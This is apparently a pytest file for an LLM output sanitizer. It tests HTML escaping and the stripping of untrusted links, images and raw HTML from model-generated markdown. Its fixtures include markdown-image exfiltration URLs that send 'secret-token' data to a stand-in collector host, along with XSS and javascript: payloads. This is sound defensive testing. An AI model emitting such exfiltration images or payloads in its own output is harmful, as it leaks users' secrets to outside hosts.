"""Tests for llmguardref.output."""

from __future__ import annotations

import pytest

from llmguardref.output import escape_html, sanitize_markdown

IMG = frozenset({"cdn.example.com"})
LINKS = frozenset({".example.com", "docs.python.org"})


def test_escape_html_script():
    assert escape_html("<script>alert(1)</script>") == "&lt;script&gt;alert(1)&lt;/script&gt;"


def test_escape_html_quotes_and_ampersand():
    assert escape_html("\"a\" & 'b'") == "&quot;a&quot; &amp; &#x27;b&#x27;"


def test_escape_html_strips_control_chars():
    assert escape_html("a\x00b\x1bc") == "abc"


def test_allowed_image_kept():
    r = sanitize_markdown("![chart](https://cdn.example.com/c.png)", image_hosts=IMG)
    assert r.text == "![chart](https://cdn.example.com/c.png)" and r.removed == []


def test_exfil_image_removed():
    text = "Summary done ![x](https://collector.example.net/p?d=secret-token)"
    r = sanitize_markdown(text, image_hosts=IMG, link_hosts=LINKS)
    assert "collector" not in r.text
    assert r.removed == ["image:https://collector.example.net/p?d=secret-token"]


def test_image_with_title_removed():
    r = sanitize_markdown('![x](https://evil.example.net/a.png "t")', image_hosts=IMG)
    assert "evil" not in r.text


def test_image_with_angle_brackets_removed():
    r = sanitize_markdown("![x](<https://evil.example.net/a.png>)", image_hosts=IMG)
    assert "evil" not in r.text


def test_http_image_on_allowed_host_removed_by_scheme():
    r = sanitize_markdown("![x](http://cdn.example.com/a.png)", image_hosts=IMG)
    assert r.text == ""


def test_image_host_suffix_needs_leading_dot():
    r = sanitize_markdown("![x](https://evilcdn.example.com/a.png)", image_hosts=IMG)
    assert r.text == ""


def test_link_to_allowed_suffix_kept():
    r = sanitize_markdown("[docs](https://help.example.com/x)", link_hosts=LINKS)
    assert r.text == "[docs](https://help.example.com/x)"


def test_suffix_entry_does_not_match_lookalike():
    r = sanitize_markdown("[docs](https://example.com.evil.net/x)", link_hosts=LINKS)
    assert r.text == "docs"


def test_disallowed_link_keeps_label_only():
    r = sanitize_markdown("see [here](https://evil.example.net/?q=data)", link_hosts=LINKS)
    assert r.text == "see here"


@pytest.mark.parametrize("url", ["javascript:alert(1)", "data:text/html;base64,AAAA", "//evil.example.net/x"])
def test_dangerous_link_schemes_removed(url):
    r = sanitize_markdown(f"[click]({url})", link_hosts=LINKS)
    assert r.text == "click"


def test_autolink_filtered():
    r = sanitize_markdown("<https://evil.example.net/x> and <https://docs.python.org/3/>", link_hosts=LINKS)
    assert "evil" not in r.text and "<https://docs.python.org/3/>" in r.text


def test_reference_definition_removed():
    text = "![logo][1]\n\n[1]: https://collector.example.net/?d=secret\n"
    r = sanitize_markdown(text, image_hosts=IMG)
    assert "collector" not in r.text
    assert any(item.startswith("refdef:") for item in r.removed)


def test_raw_html_removed():
    r = sanitize_markdown('hi <img src="https://evil.example.net/x"> <b>there</b>')
    assert "<" not in r.text and "evil" not in r.text


def test_plain_text_untouched():
    text = "Plain answer with 3 < 5 and a list:\n\n- one\n- two\n"
    assert sanitize_markdown(text).text == text


def test_raw_html_with_slash_separator_removed():
    r = sanitize_markdown('<img/src="https://evil.example.net/x">ok')
    assert r.text == "ok"


def test_link_with_parentheses_in_allowed_url_kept():
    url = "https://docs.example.com/wiki/Foo_(bar)"
    assert sanitize_markdown(f"[w]({url})", link_hosts=LINKS).text == f"[w]({url})"
